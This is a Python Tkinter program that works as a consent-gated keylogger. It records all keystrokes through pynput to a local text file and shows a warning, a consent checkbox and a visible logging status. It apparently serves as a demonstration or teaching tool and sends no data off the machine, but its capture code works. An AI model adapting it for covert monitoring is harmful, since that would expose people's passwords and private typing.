import tkinter as tk
from tkinter import messagebox
from pynput import keyboard
from datetime import datetime
import threading

LOG_FILE = "key_log.txt"
listener = None
logging_active = False

def write_to_file(key):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(key.char)
    except AttributeError:
        with open(LOG_FILE, "a") as f:
            f.write(f" [{key}] ")

def on_press(key):
    if logging_active:
        write_to_file(key)

def on_release(key):
    global logging_active
    if key == keyboard.Key.esc:
        stop_logging()

def start_listener():
    global listener
    listener = keyboard.Listener(on_press=on_press, on_release=on_release)
    listener.start()
    listener.join()

def start_logging():
    global logging_active

    if not consent_var.get():
        messagebox.showwarning(
            "Consent Required",
            "You must give explicit consent before starting the keylogger."
        )
        return

    if logging_active:
        return

    logging_active = True
    status_label.config(text="Status: Logging Active", fg="green")

    with open(LOG_FILE, "a") as f:
        f.write(f"\n\n--- Logging started at {datetime.now()} ---\n")

    t = threading.Thread(target=start_listener, daemon=True)
    t.start()

def stop_logging():
    global logging_active, listener

    if not logging_active:
        return

    logging_active = False
    status_label.config(text="Status: Logging Stopped", fg="red")

    if listener:
        listener.stop()

    with open(LOG_FILE, "a") as f:
        f.write(f"\n--- Logging stopped at {datetime.now()} ---\n")

root = tk.Tk()
root.title("Keylogger (With Consent)")
root.geometry("520x380")
root.resizable(False, False)

title = tk.Label(root, text="Keylogger", font=("Arial", 18, "bold"))
title.pack(pady=10)

warning = tk.Label(
    root,
    text="This tool records keystrokes.\nUse only with explicit permission.",
    fg="yellow",
    font=("Arial", 15),
    justify="center"
)
warning.pack(pady=5)

consent_var = tk.BooleanVar()
consent_check = tk.Checkbutton(
    root,
    text="I understand and give explicit consent to log keystrokes",
    variable=consent_var
)
consent_check.pack(pady=10)

start_btn = tk.Button(root, text="Start Logging", width=20, command=start_logging)
start_btn.pack(pady=5)

stop_btn = tk.Button(root, text="Stop Logging", width=20, command=stop_logging)
stop_btn.pack(pady=5)

status_label = tk.Label(root, text="Status: Not Logging", fg="green", font=("Arial", 15))
status_label.pack(pady=15)

exit_label = tk.Label(root, text="Press ESC or Stop to end logging", font=("Arial", 12))
exit_label.pack()
root.mainloop()
